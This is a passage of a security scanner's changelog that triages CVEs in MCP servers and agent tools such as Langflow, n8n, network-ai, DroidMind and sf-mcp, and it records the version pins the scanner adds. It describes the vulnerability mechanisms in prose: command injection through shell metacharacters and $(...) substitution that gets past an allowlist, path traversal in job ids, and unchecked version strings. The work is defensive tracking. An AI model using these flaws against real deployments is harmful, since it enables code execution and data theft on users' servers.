from 0.10.0 below 1.6.0, MEDIUM.** NVD: "From 0.10.0 until 1.6.0, ezBookkeeping constructs its Gin
router with gin.New() without configuring SetTrustedProxies, causing c.ClientIP() to trust a
spoofed X-Forwarded-For value." A valid MCP or API token is still required for protected actions.
The gate it opens is the MCP endpoint's own: the range starts where `mcp_allowed_remote_ips`
arrives (`pkg/middlewares/mcp_server_ip_limit.go`, absent at 0.9.0, present at 0.10.0), and the
API-token allowlist came later (absent at 1.2.0, present at 1.5.1), the same shape as pgEdge's
CVE-2026-125321. ezBookkeeping is a Go server whose README runs the Docker Hub image, and the
labels name each tag's commit: 0.10.0 is 06ef2220, OSV's `introduced` commit; 1.5.1 (6fa9816c)
still sets no trusted proxies; 1.6.0 (e5c12d37) carries d79a5beb, which accepts forwarding headers
only from configured trusted proxies, by default the private and loopback ranges, so the
remediation also says to narrow them. `latest` was the 2.1.1 digest on 2026-11-11, and the
`SNAPSHOT-<date>` tags state no version. OSV's GHSA-wchh-mrv2-5h4q names the Go module from 0.10.0
below 1.6.0, so after `aak update` AAK-KNOWN-VULN-001 reports a go.mod requiring an affected
release (measured on v1.5.1); the image rule reads no go.mod.

### CVE-2026-123493: out of scope 2026-11-11

**Vikunja is out of scope.** NVD: "Vikunja from 2.4.0 before 2.7.1 contains an authentication
bypass vulnerability that allows disabled or locked users to retain access through API tokens owned
by their bot users." The flaw is the app's API-token check, which looks at the bot's status and not
its owner's. GHSA-5fc2-w2j4-6r8w traces it to `ValidateTokenAndGetOwner` and
`ValidateAPITokenString`, shared by the HTTP API, CalDAV, feeds and MCP alike, and Vikunja's MCP
module (`pkg/modules/mcp`) is absent from 2.4.0 to 2.6.0 and first ships in 2.7.0, the last
affected release. No MCP code is involved, and a task manager's general token handling is not a
surface this scanner pins. NVD's CNA data names the Go module `code.vikunja.io/api`, which
`nvd_feed` keeps after `aak update`, but that module declares no `/v2` path and the Go module proxy
lists it only up to v0.24.6, so no go.mod names an affected release. Fixed in 2.7.1.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-102610 | 6.4 | `fast-agent-mcp` (PyPI) | **New pin** `AAK-MCP-FASTAGENT-CVE-2026-102610-001` (MEDIUM): 0.3.18 up to 0.7.21, a stated version required. | not filed |
| CVE-2026-125320 | 5.3 | `ghcr.io/pgedge/postgres-mcp` (GHCR) | **New image pin** `AAK-MCP-PGEDGE-CVE-2026-125320-001` (HIGH): tags below 1.1.0. | not filed |
| CVE-2026-125321 | 6.5 | `ghcr.io/pgedge/postgres-mcp` (GHCR) | The same image pin. | not filed |
| CVE-2026-125322 | 6.5 | `ghcr.io/pgedge/postgres-mcp` (GHCR) | The same image pin. | not filed |
| GHSA-j7mp-839j-jrm7 | 8.1 | `ghcr.io/pgedge/postgres-mcp` (GHCR) | **Joins** the same image pin, making it HIGH: tags below 1.1.0; 1.0.0-beta2, which lacks the route, reads as 1.0.0 and is reported. | not filed |
| GHSA-r5pp-jx86-r6r9 | 8.8 | `ghcr.io/pgedge/postgres-mcp` (GHCR) | **Joins** the same image pin: tags below 1.1.0; 1.0.0-beta2, which has no custom tools, reads as 1.0.0 and is reported. | not filed |
| CVE-2026-102943 | 6.5 | `@dagucloud/dagu` (npm), `ghcr.io/dagucloud/dagu` (GHCR) | **New pin** `AAK-MCP-DAGU-CVE-2026-102943-001` (MEDIUM): 2.7.0 up to 2.11.0, the launcher where a version is stated and the image by tag. | not filed |
| CVE-2026-122140 | 5.8 | `ghcr.io/germondai/trawl` (GHCR) | **New image pin** `AAK-MCP-TRAWL-CVE-2026-122140-001` (MEDIUM): tags from 1.5.0 below 1.10.0. | not filed |
| GHSA-7qmf-c45g-5p4q | n/a | `ghcr.io/germondai/trawl` (GHCR) | **Joins** `AAK-MCP-TRAWL-CVE-2026-122140-001` (MEDIUM): the same releases, 1.5.0 to 1.9.3, fixed in 1.10.0. | not filed |
| CVE-2026-123492 | 4.9 | `b3log/siyuan` (Docker Hub) | **New image pin** `AAK-MCP-SIYUAN-CVE-2026-123492-001` (MEDIUM): tags from v3.8.0 below v3.8.9. | not filed |
| CVE-2026-86041 | 5.3 (4.0) | `mayswind/ezbookkeeping` (Docker Hub) | **New image pin** `AAK-MCP-EZBOOKKEEPING-CVE-2026-86041-001` (MEDIUM): tags from 0.10.0 below 1.6.0. | not filed |
| CVE-2026-123493 | 5.4 | Vikunja (`github.com/go-vikunja/vikunja`) | **Out of scope**: the app's API-token check, shared by every surface, with no MCP code involved. Fixed in 2.7.1. | not filed |

CVSS is each record's CVSS 3.1 score where it has one: GitHub's for pgEdge (its two GHSA records
included), Dagu and fast-agent, VulnCheck's for Trawl, SiYuan and Vikunja (their CVSS 4.0 scores
are 6.3, 6.9 and 5.3). GitHub scored ezBookkeeping in CVSS 4.0 only, and GHSA-7qmf-c45g-5p4q not at
all (the maintainer's rating is moderate).

## 2026-11-11 (v0.6.35): #1157 to #1161, #1165, #1166 and #1183, and IBM's other Langflow records

Eight issues the watcher filed between 31 Oct and 3 Nov, deferred with no scope claimed, are
IBM's NVD CNA records for Langflow OSS. They close a debt the 2026-10-30 section left open: of
IBM's Langflow OSS records past the old 1.12.0 floor, ten had a row. NVD's records whose CNA
data names IBM's "Langflow OSS", searched by IBM's CNA and by keyword over everything published
from 1 Oct to 11 Nov 2026, number 59: the 58 that section counted and CVE-2026-97677, published
on 8 Nov. The 49 with no row are read here against NVD's API records and IBM's bulletins
7290694, 7293015 and 7293016, all read on 2026-11-11. NVD text is quoted from the API records.

**All 49 join `AAK-MCP-LANGFLOW-CVE-2026-12940-001`, with no floor change.** Each CNA record
names one interval, from 1.0.0 to `lessThanOrEqual` 1.12.2, 1.12.3 or 1.12.4, with no fixed
release and no packageURL, and cites one IBM bulletin as its only reference. The bulletin names
the fix: 7290694 (2 Oct) lists 25 records for 1.0.0 to 1.12.2, fixed in 1.12.3; 7293015 (19 Oct)
lists 16 for 1.0.0 to 1.12.3, fixed in 1.12.4; 7293016 (19 Oct) lists 14 for 1.0.0 to 1.12.4,
fixed in 1.12.5. NVD's own analysis ends each range at the same release. The rule has reported
`langflow` 1.0.0 to below 1.13.0 since 0.6.30 (31 Oct), so it already reports every release the
49 list, and only its references change. The latency page dates a CVE from its ledger section,
so it counts these from 11 Nov, not from 0.6.30. No record names `langflow-base` or `lfx`, whose
rows stay at 1.12.0. The records name no code and no commit, so the ranges are IBM's. Three fixes were matched
to a record by its description and read in the source at the tags: the administrator-only gate on
built-in code execution (langflow-ai/langflow#15531, CVE-2026-110196) is absent at v1.12.4 and
present at v1.12.5 and v1.13.0; the vertex result cache scoped to the caller
(langflow-ai/langflow#15191, CVE-2026-97680) is absent at v1.12.2 and present at v1.12.3 and
v1.13.0; and stored flow credentials hidden from shared readers (langflow-ai/langflow#15343,
CVE-2026-104314) are absent at v1.12.3 and present at v1.12.4 and v1.13.0. OSV holds 48 of the 49
under their CVE ids as NVD imports with only git commit ranges, which AAK's OSV reader does not
read, has no record for PyPI `langflow` at 1.12.2, 1.12.3 or 1.12.4, and has none of
CVE-2026-97677.

**#1157, #1158, #1159 and #1183 (bulletin 7293015, fixed in 1.12.4).** NVD, CVE-2026-103092:
"IBM Langflow OSS 1.0.0 through 1.12.3 could allow a remote authenticated attacker to execute
arbitrary SQL commands due to improper access control." CVE-2026-104324 is code execution "due to
deserialization of untrusted data", CVE-2026-104328 code execution through "improper
neutralization of special elements used in an OS command", and CVE-2026-102590 information
disclosure through "a server-side request forgery vulnerability". The bulletin's nine other
records with no row are three more server-side request forgeries, three path traversals (one
overwriting files, one a ZIP export whose entries leave the extraction directory), stored
credentials returned to a user with a read or share grant, another user's background job
cancelled, and a denial of service.

**#1160, #1161, #1165 and #1166 (bulletin 7293016, fixed in 1.12.5).** NVD, CVE-2026-110196:
"IBM Langflow OSS 1.0.0 through 1.12.4 could allow a remote attacker with a low-privileged
authenticated account to bypass the administrator-only restriction and execute arbitrary code on
the server by configuring a built-in code-execution component with attacker-supplied inputs."
CVE-2026-107326 is code execution through an OS command, CVE-2026-107328 code execution through
"improper neutralization of code in eval/exec", and CVE-2026-110309 arbitrary commands through
"improper control of code generation". The bulletin's seven other records with no row are message
endpoints with no ownership check, two path traversals, secrets kept in cleartext or left in
exports, information exposed through improper authentication, and a denial of service.

**Bulletin 7290694 (fixed in 1.12.3): 25 records, one filed.** NVD published 24 on 7 Oct and
CVE-2026-97677 on 8 Nov: "IBM Langflow OSS 1.0.0 through 1.12.2 An authenticated flow author could
write attacker-controlled file content into any directory writable by the service account,
bypassing the platform's local file access isolation safeguard." Fourteen are code or command
execution, four of them (CVE-2026-93674, CVE-2026-93675, CVE-2026-97655 and CVE-2026-104334) by a
remote attacker the record does not describe as signed in. The rest are path traversals and file
writes, credentials and other data exposed to a signed-in user, a cache deserialization that needs
the server secret and write access to Redis, and a denial of service through ZIP extraction.

The watcher's NVD source arrived with #1149 on 30 Oct and reads seven days back, so it never saw
the records of 7 and 20 Oct. Of the 26 published on 29 Oct that had no row, it filed the eleven
scored 7.7 and above (#1152, #1153, #1156 and the eight here) and none of the fifteen scored 7.5
and below before they left its window on 5 Nov. It filed CVE-2026-97677 as #1222 on 11 Nov, after
this section was written; the second 2026-11-11 batch records it in the row below.

Measured with the scanner (tests/test_cve_batch_2026_11_11_langflow.py): a requirements.txt
pinning langflow 1.0.0, 1.12.2, 1.12.3 or 1.12.4, the oldest release and the last each bulletin
lists, fires, and 1.13.0 does not; `langflow-base` and `lfx` 1.12.4 do not. After `aak update`,
with a feed holding all 59 records as `nvd_feed` converts them, a uv.lock resolving langflow
1.12.2 got the rule's CRITICAL finding and, on the same line, 49 AAK-KNOWN-VULN-001 findings, one
for each record missing from the rule's references; 1.12.4 got eleven. With the references in
place the engine stands each of them down, as it does where a rule on the same line names the CVE
at or above the finding's severity, and the rule's finding is the only one. The bundled feed holds
none of the 49. The NVD records of the nine filed issues are saved unedited under
tests/fixtures/nvd_cna.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-88962 | 8.8 | `langflow` (PyPI) | **Joins** `AAK-MCP-LANGFLOW-CVE-2026-12940-001`, no floor change: 1.0.0 through 1.12.2, fixed in 1.12.3. | not filed |
| CVE-2026-93443 | 8.8 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.2, fixed in 1.12.3. | not filed |
| CVE-2026-93445 | 8.8 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.2, fixed in 1.12.3. | not filed |
| CVE-2026-93447 | 7.5 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.2, fixed in 1.12.3. | not filed |
| CVE-2026-93448 | 6.5 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.2, fixed in 1.12.3. | not filed |
| CVE-2026-93449 | 8.8 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.2, fixed in 1.12.3. | not filed |
| CVE-2026-93674 | 9.8 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.2, fixed in 1.12.3. | not filed |
| CVE-2026-93675 | 9.8 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.2, fixed in 1.12.3. | not filed |
| CVE-2026-93677 | 6.5 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.2, fixed in 1.12.3. | not filed |
| CVE-2026-93678 | 7.6 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.2, fixed in 1.12.3. | not filed |
| CVE-2026-93679 | 4.3 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.2, fixed in 1.12.3. | not filed |
| CVE-2026-97655 | 8.8 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.2, fixed in 1.12.3. | not filed |
| CVE-2026-97671 | 6.5 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.2, fixed in 1.12.3. | not filed |
| CVE-2026-97673 | 8.8 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.2, fixed in 1.12.3. | not filed |
| CVE-2026-97674 | 8.1 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.2, fixed in 1.12.3. | not filed |
| CVE-2026-97676 | 8.8 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.2, fixed in 1.12.3. | not filed |
| CVE-2026-97677 | 8.1 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.2, fixed in 1.12.3. | #1222 |
| CVE-2026-97678 | 8.8 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.2, fixed in 1.12.3. | not filed |
| CVE-2026-97679 | 8.8 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.2, fixed in 1.12.3. | not filed |
| CVE-2026-97680 | 8.3 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.2, fixed in 1.12.3. | not filed |
| CVE-2026-101329 | 6.5 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.2, fixed in 1.12.3. | not filed |
| CVE-2026-101331 | 6.5 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.2, fixed in 1.12.3. | not filed |
| CVE-2026-103360 | 6.5 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.2, fixed in 1.12.3. | not filed |
| CVE-2026-104334 | 9.8 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.2, fixed in 1.12.3. | not filed |
| CVE-2026-104335 | 8.8 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.2, fixed in 1.12.3. | not filed |
| CVE-2026-77819 | 6.5 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.3, fixed in 1.12.4. | not filed |
| CVE-2026-102590 | 7.7 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.3, fixed in 1.12.4. | #1183 |
| CVE-2026-103092 | 8.8 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.3, fixed in 1.12.4. | #1157 |
| CVE-2026-104308 | 4.3 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.3, fixed in 1.12.4. | not filed |
| CVE-2026-104309 | 6.5 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.3, fixed in 1.12.4. | not filed |
| CVE-2026-104310 | 4.3 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.3, fixed in 1.12.4. | not filed |
| CVE-2026-104312 | 6.8 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.3, fixed in 1.12.4. | not filed |
| CVE-2026-104314 | 6.5 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.3, fixed in 1.12.4. | not filed |
| CVE-2026-104315 | 4.3 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.3, fixed in 1.12.4. | not filed |
| CVE-2026-104316 | 6.5 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.3, fixed in 1.12.4. | not filed |
| CVE-2026-104324 | 8.8 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.3, fixed in 1.12.4. | #1158 |
| CVE-2026-104328 | 8.8 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.3, fixed in 1.12.4. | #1159 |
| CVE-2026-104331 | 5.4 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.3, fixed in 1.12.4. | not filed |
| CVE-2026-77817 | 6.5 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.4, fixed in 1.12.5. | not filed |
| CVE-2026-90991 | 6.5 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.4, fixed in 1.12.5. | not filed |
| CVE-2026-107326 | 8.8 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.4, fixed in 1.12.5. | #1160 |
| CVE-2026-107328 | 8.8 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.4, fixed in 1.12.5. | #1161 |
| CVE-2026-107366 | 8.3 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.4, fixed in 1.12.5. | not filed |
| CVE-2026-110190 | 6.5 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.4, fixed in 1.12.5. | not filed |
| CVE-2026-110196 | 8.8 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.4, fixed in 1.12.5. | #1165 |
| CVE-2026-110200 | 6.5 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.4, fixed in 1.12.5. | not filed |
| CVE-2026-110244 | 6.5 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.4, fixed in 1.12.5. | not filed |
| CVE-2026-110245 | 7.5 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.4, fixed in 1.12.5. | not filed |
| CVE-2026-110309 | 8.8 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.4, fixed in 1.12.5. | #1166 |

CVSS is NVD's own CVSS 3.1 score where NVD has scored the record, as the issues give it, and IBM's
otherwise. Where both exist they differ for twelve: CVE-2026-93443 (IBM 7.5), CVE-2026-93445
(8.1), CVE-2026-93449 (8.5), CVE-2026-93675 (8.8), CVE-2026-93677 (7.7), CVE-2026-101331 (7.7),
CVE-2026-103360 (8.1), CVE-2026-102590 (5.0), CVE-2026-103092 (8.5), CVE-2026-104312 (3.5),
CVE-2026-107328 (9.9) and CVE-2026-110244 (8.8). The rule stays CRITICAL: the releases these list
are the ones it already reported for IBM's 9.8 records of 29 Oct.

## 2026-11-11 (v0.6.35): five n8n records in the advisory feed, and a new rule for network-ai

Seven VulnCheck records the watcher filed `pin floor stale` between 1 and 3 Nov, deferred for
0.6.32 and 0.6.33 with no scope claimed. Each is read here against NVD's API record, its CNA
record, its GitHub advisory, OSV and the published packages, all read on 2026-11-11. NVD text is
quoted from the API record, and the records are saved unedited under tests/fixtures/nvd_cna.

**n8n (#1167, #1169, #1172, #1173, #1182) gets no pin: `AAK-KNOWN-VULN-001` reports all five
after `aak update`.** NVD, CVE-2026-118645: "n8n before 1.123.85, 2.x before 2.43.5, and 2.44.x
before 2.44.1 contains a filter injection vulnerability in the Quick Base node, which sends the
Where filter to the Quick Base API as raw query text." CVE-2026-118643 and CVE-2026-118647 carry
the same three ranges and store a credential's secret in execution error data, in the Git,
MongoDB Atlas Vector Store and Google Cloud Storage nodes and in the SeaTable Trigger. CVE-2026-118649:
"n8n before 2.43.5 and 2.44.x before 2.44.1 accepts a client-supplied workflow ID and caches each
workflow's owner project in memory by that ID", so a crafted ID opens every project's Data Table
rows. CVE-2026-118644: "n8n before 2.41.5 and 2.42.x before 2.42.2 passes a failed workflow's full
execution context, including the identity of the user who started the run, to the configured
error workflow." The watcher titled each against `AAK-MCP-N8N-CVE-2026-72768-001`, whose floor is
2.41.4 with 2.42.0 as an `also` range. That rule reports defects on n8n's MCP surface, and like
#1155's record these are not: their advisories (GHSA-65mv-v8rp-54wc, GHSA-qmvv-q3c9-wpp7,
GHSA-crfj-5wv6-8v86, GHSA-wvjj-qg37-pv73, GHSA-pcr3-v5vr-qppf) name workflow nodes, the
workflow-project cache and the error-workflow run, and no MCP path. Checked in the source: at
2.43.4 the MCP `create_workflow_from_code` tool never takes a workflow ID from its caller, so the
crafted ID comes through the REST create path, whose DTO 2.43.5 restricts; and the change that
closes CVE-2026-118644 is in `execute-error-workflow.ts`, which stops handing the run's identity
to the error workflow, while the MCP `update_workflow` tool already checked read access to the
error workflow before it. So the floor stays: a raise would report 2.41.4 to 2.43.4 under the MCP
rule's flaws. VulnCheck's CNA records name `pkg:npm/n8n`, so `aak update` maps them with no map
row. The fixed releases were read in the source at each line's tags: the Quick Base, SeaTable and
Git fixes are absent at 1.123.84, 2.41.7, 2.42.7, 2.43.4 and 2.44.0 and present at 1.123.85,
2.43.5, 2.44.1 and 2.45.0; the workflow-project cache fix is the same on 2.x and still absent at
1.123.85, as its record, which starts at the first release, says; the error-workflow fix is
present at 2.41.5 and 2.42.2 and absent at 2.41.4 and 2.42.1. The 2.41.x and 2.42.x lines have no
release with the first four fixes. The lower bounds, the first release and 2.0.0, are the
records' and were not read. Measured with the scanner on a feed holding each record as `nvd_feed`
converts it: an npm lockfile resolving n8n 2.41.4 reports all five at HIGH and no n8n pin fires,
2.43.4 and 2.44.0 report four, and 2.43.5, 2.44.1 and 2.45.0 report none. None is bundled, since
`tests/test_pin_floors_vs_advisories.py` holds the bundled feed to the pins, so without
`aak update` they are not reported. OSV's answer for n8n 2.43.4 today holds none of them.

**Network-AI (#1179, #1180) gets `AAK-NETWORKAI-CVE-2026-120311-001`: npm `network-ai` from 5.0.0
below 5.15.5, HIGH.** NVD, CVE-2026-120311: "Network-AI from 5.13.4 before 5.15.5 contains a path
traversal vulnerability in FileJobStore that allows attackers to read or delete arbitrary .json
files by supplying traversal sequences in the job id." CVE-2026-120312 is the same flaw in
AgentVCR, "that allows attackers controlling the cassette name to read or write arbitrary .json
files." The watcher titled both against `AAK-MCP-NETWORKAI-CVE-2026-109332-001`, the LOW pin for
the MCP SSE transport's cross-origin answers, whose floor is 5.15.2. These are another flaw at
CVSS 8.8, so neither joins it or the HIGH hook pin beside it, and they are two flaws in two
modules (GHSA-v64j-mc7x-c7x7, GHSA-mfxv-jg44-xj48), not duplicates. One rule carries both, since
they share a range, a fix and a severity. Checked in the npm tarballs: both modules first ship in
5.0.0 and join the directory and the caller's name unchecked in 5.0.0, 5.5.0, 5.10.0, 5.12.7,
5.13.3, 5.13.4, 5.14.0 and 5.15.4; 4.15.3 has neither; 5.15.5 routes every name through
`InputSanitizer.safeChildPath`. Both records and both advisories start at 5.13.4, and the
advisories say the modules are absent from 5.13.3, which ships them, so the rule starts at 5.0.0:
the feed, which reads a record's range, would leave 5.0.0 to 5.13.3 unreported. No MCP tool, hook
or CLI in the package calls either class, so the rule has no MCP id, and an application is exposed
when it hands them a name a request, a test parameter or an agent's output sets. It is a pin
rather than a feed entry because the classes are the library's agent job queue and its agent
record-and-replay, and the advisories show the write and delete halves rewriting AuthGuardian's
trust-level and grant files, so an agent the configuration denies is granted. `latest` is 6.0.1,
fixed, so a stated version is required. Measured with the scanner: package.json entries at 5.0.0,
5.13.3 and 5.15.4 fire, and 4.15.3, 5.15.5, `latest` and `^5.15.5` do not; with both records cached
as `aak update` writes them, `AAK-KNOWN-VULN-001` fires from 5.13.4 and stands down on the line the
rule reports. OSV holds neither record: its nine network-ai records are all fixed by 5.12.2.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-118643 | 8.2 | `n8n` (npm) | **Advisory feed, after `aak update`**: `AAK-KNOWN-VULN-001` reports below 1.123.85, 2.0.0 to 2.43.5 and 2.44.0 to 2.44.1. No pin. | #1172 |
| CVE-2026-118644 | 7.7 | `n8n` (npm) | **Advisory feed, after `aak update`**: `AAK-KNOWN-VULN-001` reports below 2.41.5 and 2.42.0 to 2.42.2. No pin. | #1182 |
| CVE-2026-118645 | 8.7 | `n8n` (npm) | **Advisory feed, after `aak update`**: `AAK-KNOWN-VULN-001` reports below 1.123.85, 2.0.0 to 2.43.5 and 2.44.0 to 2.44.1. No pin. | #1167 |
| CVE-2026-118647 | 8.2 | `n8n` (npm) | **Advisory feed, after `aak update`**: `AAK-KNOWN-VULN-001` reports below 1.123.85, 2.0.0 to 2.43.5 and 2.44.0 to 2.44.1. No pin. | #1173 |
| CVE-2026-118649 | 8.3 | `n8n` (npm) | **Advisory feed, after `aak update`**: `AAK-KNOWN-VULN-001` reports below 2.43.5 and 2.44.0 to 2.44.1. No pin. | #1169 |
| CVE-2026-120311 | 8.8 | `network-ai` (npm) | **New pin** `AAK-NETWORKAI-CVE-2026-120311-001` (HIGH): 5.0.0 up to 5.15.5, a stated version required. | #1179 |
| CVE-2026-120312 | 8.8 | `network-ai` (npm) | **New pin**, the same rule: 5.0.0 up to 5.15.5, a stated version required. | #1180 |

CVSS is each record's CVSS 3.1 score, VulnCheck's.

## 2026-11-11 (v0.6.35): nine keyword-feed records, five new pins, three out of scope, one deferred

The watcher filed these from NVD's keyword feed between 27 and 29 Oct (#1103 to #1107,
#1131 to #1133, #1139), and each was deferred with no scope claimed. Each is read here
against NVD's API record, its CNA record, OSV and the published packages, all on
2026-11-11. Five get new pins, each measured with the scanner on a firing fixture and a
negative one after its range was read in the published artifacts. Three are out of scope:
a Gemini CLI extension, an Anki add-on and a desktop emulator, none on a registry. One,
esp-mcp, ships only from a git repository with no release and is deferred. NVD text is
quoted from the API records. OSV holds nothing for `@ai-sdlc/plugin-mcp-server`,
`droidmind` or `sf-mcp`; it holds the GHSA records of `langgraph-api` and
`functype-mcp-server`, and none of the five is in the bundled advisory feed.

### CVE-2026-117558 (#1103): new pin 2026-11-11

**The ai-sdlc MCP server gets `AAK-MCP-AISDLC-CVE-2026-117558-001`: npm
`@ai-sdlc/plugin-mcp-server` below 0.32.0, HIGH.** NVD: "The ai-sdlc plugin MCP server
through 0.31.2 contains an OS command injection vulnerability that allows attackers to
execute commands by supplying shell metacharacters in the repo argument." VulnCheck's CNA
data names `pkg:npm/%40ai-sdlc/plugin-mcp-server` through 0.31.2. Checked in the published
packages: 0.8.1, the first release (2026-04-30), and 0.31.2 build the `gh issue view` and
`gh pr view` commands of `check_issue` and `check_pr_status` as strings holding `--repo
${repo}` and run them with `execSync`; 0.32.0 (2026-10-27) calls `execFileSync('gh', [...])`
and accepts only an owner/name `repo` (ai-sdlc-framework/ai-sdlc#1982, 717d7ecf), and
0.42.0, the newest, does the same. `latest` is 0.42.0, so a stated version is required.
The project's Claude Code plugin runs the server from its own `node_modules` by path and
names the version in `plugin.json` `runtimeDependencies`, which AAK does not read; on the
main branch that file named 0.9.2 on 2026-11-11, and the limitations say so.

### CVE-2026-117559 (#1104): new pin 2026-11-11

**DroidMind gets `AAK-MCP-DROIDMIND-CVE-2026-117559-001`: PyPI `droidmind`, every version,
HIGH.** NVD: "DroidMind through 0.4.0 contains a command injection vulnerability that
allows MCP clients to bypass the shell command allowlist by using $(...) or backtick
substitution." Checked in the PyPI wheels of 0.2.0, the first release, and 0.4.0, the
newest (2026-01-07): `validate_shell_command` checks only the first word of a command
against `ALLOWED_SHELL_COMMANDS`, beside a pattern list that has neither substitution form,
and `Device.list_directory` runs `ls -la {path}` with no check. hyperb1iss/droidmind#17 is
open and the repository's newest commit is the 0.4.0 release, so the pin is presence-only,
like `mcp-ffmpeg`. The README's own launch, `uvx --from
git+https://github.com/hyperb1iss/droidmind droidmind`, names no release and is not
reported; the limitations say so and a fixture holds the miss.

### CVE-2026-117561 (#1106): new pin 2026-11-11

**sf-mcp gets `AAK-MCP-SFMCP-CVE-2026-117561-001`: npm `sf-mcp`, every version, HIGH.**
NVD: "Codefriar sf-mcp through 1.3.2 contains an OS command injection vulnerability that
allows attackers to execute shell commands by supplying crafted Salesforce CLI tool flag
values." Checked in all four npm packages, 1.1.0 (2025-03-28) to 1.3.2 (2025-05-27):
`escapeValue` in `build/utils.js` wraps a value in double quotes only when it holds a
space, and `build/sfCommands.js` runs the assembled command string with `execSync`. 1.3.2
is the newest release and the repository's newest commit, and codefriar/sf-mcp#17 is open,
so the pin is presence-only and npm only: PyPI's `sf-mcp` (0.1.x) is Signal Found's
server, another project and the second negative fixture. The README's `npx -y
codefriar/sf-mcp` is a GitHub reference rather than the npm name, and the package's
executable is `sfmcp`, so neither is reported.

### CVE-2026-118668 (#1133): new pin 2026-11-11

**langgraph-api gets `AAK-MCP-LANGGRAPH-API-CVE-2026-118668-001`: PyPI `langgraph-api` from
0.1.2 below 0.15.0, HIGH.** NVD: "From 0.1.2 until 0.15.0, JavaScript or TypeScript custom
authentication Store authorization handlers can return a rewritten namespace that is not
carried across the runtime boundary and applied before the Store operation."
GHSA-4hm6-w6qq-w73v gives `>= 0.1.2, < 0.15.0`. Checked in the PyPI wheels: 0.1.0 has no
JS auth bridge; 0.1.2's `handle_js_auth_event` copies back only the handler's `metadata`;
0.15.0 (2026-09-25) adds `_apply_auth_mutations` and the sidecar's `collectMutations`.
langgraph-api keeps older lines alive, and 0.12.12, 0.13.8 and 0.14.10, the newest of
each (0.14.10 published 2026-11-06), do not carry the fix, so every release below 0.15.0
from 0.1.2 is reported; 0.15.13 carries it. It is its own HIGH rule beside
`AAK-MCP-LANGGRAPH-API-CVE-2026-55235-001` (MEDIUM, floor 0.10.0), a different flaw, so a
declaration from 0.1.2 to 0.9.x gets both findings. `latest` is 0.17.1, so a stated version
is required. The rule reads the version, not `langgraph.json`, so a deployment with Python
custom auth is reported too; the limitations say so.

### CVE-2026-59176 (#1139): new pin 2026-11-11

**functype-mcp-server gets `AAK-MCP-FUNCTYPE-CVE-2026-59176-001`: npm `functype-mcp-server`
below 1.4.4, HIGH.** NVD: "Prior to 1.4.4, the `set_functype_version` MCP tool in
`functype-mcp-server` accepts an unconstrained `version` string using only `z.string()`
validation in `packages/mcp-server/src/index.ts` and interpolates it into
`functype@<version>` for `pnpm add`." GHSA-wcjj-9m6g-2fr2 (published 2026-06-20) gives
